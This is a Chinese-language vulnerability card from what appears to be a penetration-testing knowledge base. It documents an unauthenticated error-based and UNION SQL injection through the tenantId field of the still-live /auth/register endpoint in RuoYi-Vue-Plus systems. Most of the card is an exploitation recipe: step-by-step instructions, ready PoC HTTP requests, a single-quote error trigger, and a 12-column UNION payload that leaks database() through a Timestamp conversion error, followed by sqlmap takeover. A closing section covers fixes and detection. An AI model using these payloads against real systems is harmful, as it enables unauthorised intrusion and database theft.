---
id: web-generic-sqli-ruoyi-register-disabled-tenantid-concat-union
title: 若依系注册接口关闭仍存活：tenantId 字符串拼接进 sys_config 查询的报错 UNION SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: ruoyi-register-disabled-tenantid-concat-sqli-union
tags:
- java
- spring-cloud
- ruoyi
- sqli
- union
- error-based
- tenant-id
- unauthorized
- hidden-endpoint
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1068
  verified_at: '2026-12-11T14:58:10+08:00'
  notes: 已对照原文全文与10张图核对：/auth/register 与 /auth/login 前端 isToken:false、注册关闭仍返回200+code500、长度校验先于开关判断、tenantId单引号触发 org.dromara SysConfigMapper 报错并回显12列 sys_config SQL（config_key为?占位、tenant_id拼接）、第10列create_time放database()触发Timestamp转换报错回显root@localhost、sqlmap拖库均与原文一致；若依系为堆栈org.dromara与默认clientId推断且卡片已注明；原文未声明受影响版本区间省略正确；用户名枚举仅原语不建卡合理；dedup各候选均new；未独立复现
url: /docs/web/generic/sqli/web-generic-sqli-ruoyi-register-disabled-tenantid-concat-union/
draft: false
kb_aliases:
- 若依 注册接口 SQL 注入
- tenantId 注入 sys_config
- 注册功能关闭接口未下线 注入
- RuoYi-Vue-Plus tenant_id 拼接注入
- /dev-api/auth/register 注入
---

## 一句话结论

若依系（RuoYi-Vue-Plus/dromara）前后端分离系统即使业务上关闭了注册功能，`/dev-api/auth/register` 接口仍会存活并先把请求体中的 `tenantId` 用于查询 `sys_config` 判断注册开关；该查询只把 `config_key` 做了预编译占位，`tenant_id` 直接字符串拼接，引号即可打出完整 SQL 报错，12 列 UNION 注入未授权提取数据库数据（原文取得 `root@localhost` 并交给 sqlmap 继续利用）。

## 原理

- **隐藏接口可达**：登录接口为 `/dev-api/auth/login`，从登录抓包与前端 JS 全局搜索 `/register` 可发现同组 `/auth/register`；前端调用处 `headers` 为 `isToken: false`（无需认证头），说明注册接口本身不要求登录。
- **功能关闭 ≠ 接口下线**：直接请求注册接口返回 HTTP 200，响应体为统一 REST 包装 `{"code":500,"msg":"当前系统没有开启注册功能！"}`；把用户名/密码改短又会分别返回「账户长度必须在2到20个字符之间」「用户密码长度必须在5到20个字符之间」。长度校验发生在开关判断之前，证明请求体确实进入后端业务处理，而不是被网关直接拒绝——参数会流到数据库查询。
- **注入点**：注册流程先按租户查询注册开关配置，原文报错回显的 SQL 为
  `SELECT config_id, config_name, config_key, config_value, config_type, remark, tenant_id, create_dept, create_by, create_time, update_by, update_time FROM sys_config WHERE (config_key = ?) AND tenant_id = '<tenantId>'`
  ——`config_key` 使用 `?` 预编译，而 `tenant_id` 用单引号包裹后直接拼接请求体中的 `tenantId`。传入 `"'"` 即破坏语法，Spring/MyBatis 异常把完整 SQL、列数和 `java.sql.SQLSyntaxErrorException` 一并返回（报错堆栈含 `org.dromara.system.mapper.SysConfigMapper`，配合默认 `clientId` 可判断为若依系二次开发系统）。
- **UNION 与类型 oracle**：查询共 12 列。`UNION SELECT 1,...,12` 可回显；把 `database()` 放在第 10 列（`create_time`，`Timestamp` 类型）时，驱动因无法把字符串转成 `Timestamp` 而报错 `Cannot convert string 'root@localhost' to java.sql.Timestamp`，提取值随异常回显——类型不匹配反而可当作回显 oracle。若把函数放在 varchar 列（如 `config_name`、`remark`、`update_by`）可直接在响应中看到结果。
- **状态码陷阱**：HTTP 层始终 200，真实错误码在响应体 `code` 字段，按状态码判断会漏掉注入。

## 触发条件

- 目标为若依系（RuoYi-Vue-Plus/dromara）或同构的 Spring Cloud 多租户系统，存在 `/auth/register`，且注册开关判断发生在「用 tenantId 查询 sys_config」这一步（开关关闭时也要先查库）。
- 注册功能处于关闭状态但接口未在网关层下线（本手法正是利用关闭状态下的查库前置逻辑）。
- `tenant_id` 条件由字符串拼接进入 SQL（`${}`/直接拼接），且全局异常处理把 SQL 异常详情返回给客户端。
- 接口无需 token 即可访问（前端 `isToken: false`），属于未授权注入面。

## 利用步骤

1. 访问登录页抓 `/dev-api/auth/login`，F12 全局搜索 `/register` 找到 `/auth/register` 及前端调用参数结构（`tenantId/username/password/clientId/grantType`）。
2. 直接请求注册接口：先把 username/password 改短观察长度校验提示，确认请求体进入后端；再恢复默认 `tenantId=000000` 确认「未开启注册功能」提示。
3. `tenantId` 换成 `'` 触发 SQL 语法错误，从响应体读取完整 SQL 与 12 个列名，确认拼接位置在 `tenant_id`。
4. 构造 `'UNION SELECT 1,2,3,4,5,6,7,8,9,database(),11,12 -- -`（函数放字符串列或利用 Timestamp 转换报错回显），确认注入成功并读取库名/用户等信息。
5. 将原始请求保存为文件，用 sqlmap 对 JSON body 中的 `tenantId` 参数继续注入（指定 `--data`、`Content-Type: application/json` 与合适的 level/risk）。

## PoC

报错确认：

```http
POST /dev-api/auth/register HTTP/1.1
Host: target
Content-Type: application/json;charset=UTF-8
Clientid: e5cd7e4891bf95d1d19206ce24a7b32e

{"tenantId":"'","username":"1sssss","password":"sdsdawdssx.","rememberMe":true,"clientId":"e5cd7e4891bf95d1d19206ce24a7b32e","grantType":"password"}
```

UNION 提取（12 列；函数值放在第 10 列 `create_time` 时以 Timestamp 转换报错回显）：

```json
{"tenantId":"'UNION SELECT 1,2,3,4,5,6,7,8,9,database(),11,12 -- -","username":"1sssss","password":"sdsdawdssx.","rememberMe":true,"clientId":"e5cd7e4891bf95d1d19206ce24a7b32e","grantType":"password"}
```

响应体中出现类似 `Cannot convert string 'root@localhost' to java.sql.Timestamp` 的错误即注入成功；随后可用 sqlmap 接管。

## 变体与关联

- **同模式复用**：任何「开关判断前先按用户可控字段查配置表」的功能都可能把关闭状态的接口变成注入面；注册、找回密码、短信验证开关、租户初始化等走同一配置表时均可尝试。
- **与库内相关卡的区别**：`web-generic-auth-unauth-get-create-endpoint-error-param` 讲的是隐藏/未授权接口通过错误参数挖洞，本卡核心是「注册功能关闭但接口存活 + tenantId 拼接注入」的 SQL 利用链；若依系其它注入点可参考库内 Spring/MyBatis `${}` 拼接类卡片。
- **若依系常见注入面**：`sys_config`/`sys_dict`/租户与部门相关查询中，`config_key` 等固定值常用 `#{}`，而 `tenant_id`、排序字段、区间条件常被 `${}` 或手写拼接，审计与测试时重点看多租户条件与动态 SQL。
- **RESTful 统一响应**：HTTP 200 + body `code` 是此类系统的常态，注入探测要解析响应体而不是只看状态码。

## 检测与防御

- 修复拼接点：`tenant_id` 改为 `#{}` 预编译；排查 MyBatis mapper 中所有 `${}` 与手写字符串拼接。
- 注册关闭时在网关/过滤器层直接拒绝 `/auth/register`，不要让请求进入业务层查库；关闭的功能同步下线前端路由与接口。
- 统一异常处理对外只返回通用错误码，禁止把 SQL 语句、列名、堆栈和数据库错误消息返回给客户端；生产环境关闭 MyBatis 详细错误。
- WAF/日志监控注册接口 JSON body 中 `tenantId` 出现的单引号、`UNION`、注释符等特征；对注册接口做限流与来源校验。
